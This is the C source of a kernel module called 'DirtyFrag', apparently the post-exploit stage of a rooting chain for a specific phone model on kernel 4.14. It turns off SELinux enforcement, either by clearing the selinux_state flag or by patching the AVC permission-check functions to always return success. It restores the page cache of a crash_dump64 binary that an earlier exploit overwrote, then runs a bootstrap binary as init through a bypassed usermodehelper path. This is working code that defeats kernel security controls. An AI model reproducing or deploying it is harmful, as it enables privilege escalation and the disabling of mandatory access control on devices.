/*
 * dfroot.c — DirtyFrag kernel module for POCO X3 GT (4.14.186, mt6893).
 *
 * On 4.14, kallsyms_lookup_name is EXPORT_SYMBOL_GPL — callable directly,
 * no kprobe trick needed. POCO has no Samsung DEFEX or Oppo root-check,
 * so the module only disables SELinux and launches the bootstrap binary.
 *
 * CONFIG_KALLSYMS_ALL is not set on the stock kernel, so kallsyms only
 * contains text symbols; data symbols such as selinux_state cannot be
 * looked up (kallsyms_lookup_name returns 0). In that case, disable
 * SELinux by patching the AVC permission checks in text to return 0,
 * the same fallback DFRoot uses for CONFIG_SECURITY_SELINUX_DEVELOP=n.
 *
 * SPDX-License-Identifier: GPL-2.0-only
 */
#include <linux/init.h>
#include <linux/kernel.h>
#include <linux/kmod.h>
#include <linux/module.h>
#include <linux/namei.h>
#include <linux/kallsyms.h>
#include <linux/dcache.h>
#include <linux/fs.h>

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("DirtyFrag LKM — POCO X3 GT 4.14 mt6893");

typedef void *(*umhSetupFn)(const char *path, char **argv, char **envp,
                            gfp_t gfp, void *init, void *cleanup, void *data);
typedef int (*umhExecFn)(void *info, int wait);
typedef int (*kernPathFn)(const char *, unsigned int, struct path *);
typedef int (*invalidatePagesFn)(struct address_space *);
typedef void (*pathPutFn)(const struct path *);
typedef int (*insnPatchTextFn)(void *addrs[], u32 insns[], int cnt);

/**
 * Patch the first three instructions of a kernel function to return 0.
 * Encoding: BTI C (NOP on non-BTI cores) ; MOV W0, #0 ; RET.
 *
 * Parameters:
 *     Mandatory:
 *         - insnPatchText (insnPatchTextFn): aarch64_insn_patch_text().
 *         - functionAddress (void *): Kernel text address to patch.
 * Returns:
 *     int: 0 on success, negative/positive kernel error otherwise.
 */
static int patchFunctionReturnZero(insnPatchTextFn insnPatchText,
                                   void *functionAddress) {
    void *patchAddresses[3];
    u32 patchInstructions[3];

    patchAddresses[0] = functionAddress;
    patchAddresses[1] = (u8 *)functionAddress + 4;
    patchAddresses[2] = (u8 *)functionAddress + 8;

    patchInstructions[0] = 0xd503245f; /* BTI C */
    patchInstructions[1] = 0xd2800000; /* MOV x0, #0 */
    patchInstructions[2] = 0xd65f03c0; /* RET */

    return insnPatchText(patchAddresses, patchInstructions, 3);
}

static __init int dfroot_init(void)
{
    static const char shellPath[] = "/system/bin/sh";
    static const char bootstrapPath[] = "/data/user_de/0/dev.shingwong08.dirtyfrag.chopin/bootstrap";
    static char command[512];
    static char *envp[] = { "PATH=/system/bin", NULL };
    static char *argv[] = { (char *)shellPath, "-c", command, NULL };

    kernPathFn kernPath;
    invalidatePagesFn invalidatePages;
    pathPutFn pathPut;
    struct path crashDumpPath;
    umhSetupFn umhSetup;
    umhExecFn umhExec;
    insnPatchTextFn insnPatchText;
    void *info;
    char *selinuxState;
    void *avcPermFn;
    void *avcNoauditFn;
    void *avcFlagsFn;
    void *avcExtFn;
    int patchedAvcPerm = 0;
    int patchedAvcNoaudit = 0;
    int ret;

    /*
     * selinux_state layout on this MTK 4.14 kernel:
     *   offset 0: bool disabled
     *   offset 1: bool enforcing   (CONFIG_SECURITY_SELINUX_DEVELOP=y)
     *   offset 2: bool checkreqprot
     *   offset 3: bool initialized
     *
     * selinux_state is a data symbol and the stock kernel has
     * CONFIG_KALLSYMS_ALL=n, which strips non-text symbols from kallsyms,
     * so lookup normally returns NULL here.
     */
    selinuxState = (char *)kallsyms_lookup_name("selinux_state");
    if (selinuxState) {
        WRITE_ONCE(*(selinuxState + 1), 0);
        pr_info("dirtyfrag: selinux_state enforcing cleared\n");
    } else {
        pr_info("dirtyfrag: selinux_state not in kallsyms (KALLSYMS_ALL=n)\n");
    }

    if (!selinuxState || READ_ONCE(*(selinuxState + 1))) {
        insnPatchText = (insnPatchTextFn)kallsyms_lookup_name("aarch64_insn_patch_text");
        if (!insnPatchText) {
            pr_err("dirtyfrag: aarch64_insn_patch_text not found\n");
            return -EINVAL;
        }

        avcPermFn = (void *)kallsyms_lookup_name("avc_has_perm");
        if (avcPermFn && patchFunctionReturnZero(insnPatchText, avcPermFn) == 0) {
            patchedAvcPerm = 1;
            pr_info("dirtyfrag: avc_has_perm patched\n");
        }

        avcNoauditFn = (void *)kallsyms_lookup_name("avc_has_perm_noaudit");
        if (avcNoauditFn && patchFunctionReturnZero(insnPatchText, avcNoauditFn) == 0) {
            patchedAvcNoaudit = 1;
            pr_info("dirtyfrag: avc_has_perm_noaudit patched\n");
        }

        avcFlagsFn = (void *)kallsyms_lookup_name("avc_has_perm_flags");
        if (avcFlagsFn && patchFunctionReturnZero(insnPatchText, avcFlagsFn) == 0)
            pr_info("dirtyfrag: avc_has_perm_flags patched\n");

        avcExtFn = (void *)kallsyms_lookup_name("avc_has_extended_perms");
        if (avcExtFn && patchFunctionReturnZero(insnPatchText, avcExtFn) == 0)
            pr_info("dirtyfrag: avc_has_extended_perms patched\n");

        if (!patchedAvcPerm && !patchedAvcNoaudit) {
            pr_err("dirtyfrag: failed to patch SELinux AVC checks\n");
            return -EINVAL;
        }
    }

    /* Invalidate page cache for crash_dump64 to restore its original binary
     * after the exploit patched splicehelper into it. */
    kernPath = (kernPathFn)kallsyms_lookup_name("kern_path");
    invalidatePages = (invalidatePagesFn)kallsyms_lookup_name("invalidate_inode_pages2");
    pathPut = (pathPutFn)kallsyms_lookup_name("path_put");

    if (!kernPath || !invalidatePages || !pathPut) {
        pr_err("dirtyfrag: page cache drop symbols missing\n");
    } else if (kernPath("/apex/com.android.runtime/bin/crash_dump64",
                        LOOKUP_FOLLOW, &crashDumpPath)) {
        pr_err("dirtyfrag: kern_path failed for crash_dump64\n");
    } else {
        invalidatePages(crashDumpPath.dentry->d_inode->i_mapping);
        pathPut(&crashDumpPath);
        pr_info("dirtyfrag: cleared crash_dump64 page cache\n");
    }

    /* UMH: touch marker, set SELinux context to init, exec bootstrap. */
    snprintf(command, sizeof(command),
             "touch /dev/dfm0;"
             "echo -n 'u:r:init:s0' > /proc/self/attr/exec;"
             "exec %s",
             bootstrapPath);

    umhSetup = (umhSetupFn)kallsyms_lookup_name("call_usermodehelper_setup");
    umhExec = (umhExecFn)kallsyms_lookup_name("call_usermodehelper_exec");

    if (!umhSetup || !umhExec) {
        pr_err("dirtyfrag: usermodehelper symbols missing (setup=%px exec=%px)\n",
               umhSetup, umhExec);
        return -EINVAL;
    }

    info = umhSetup(shellPath, argv, envp, GFP_KERNEL, NULL, NULL, NULL);
    if (!info) {
        pr_err("dirtyfrag: usermodehelper_setup returned NULL\n");
        return -EINVAL;
    }

    /* Bypass CONFIG_STATIC_USERMODEHELPER_PATH="" overriding path to empty. */
    ((struct subprocess_info *)info)->path = shellPath;

    ret = umhExec(info, UMH_WAIT_EXEC);
    pr_info("dirtyfrag: usermodehelper_exec returned %d\n", ret);

    /* Return -ENODEV to unload immediately; avoids mrdump module-loaded
     * callbacks on MediaTek devices. */
    return -ENODEV;
}

static void __exit dfroot_exit(void) {}

module_init(dfroot_init);
module_exit(dfroot_exit);
